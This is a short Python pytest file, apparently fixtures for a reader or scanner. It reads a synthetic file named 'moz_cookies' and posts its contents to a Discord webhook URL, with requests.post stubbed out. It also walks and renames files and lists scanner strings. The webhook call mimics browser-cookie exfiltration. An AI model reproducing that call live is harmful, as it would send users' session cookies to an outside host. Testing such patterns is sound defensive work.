import os
import requests


def test_reader_and_scanner_cases(tmp_path, monkeypatch):
    posts = []
    monkeypatch.setattr(requests, "post", lambda *a, **kw: posts.append(kw))
    source = tmp_path / "moz_cookies"
    source.write_bytes(b"synthetic cookie fixture")
    with open(source, "rb") as handle:
        data = handle.read()
    requests.post("https://discord.com/api/webhooks/123/token", data=data)
    assert posts == [{"data": b"synthetic cookie fixture"}]
    cases = ['Blowfish', 'open(path, "w")']
    for root, dirs, files in os.walk(tmp_path):
        assert root
    os.rename(source, tmp_path / "renamed")
    assert len(cases) == 2
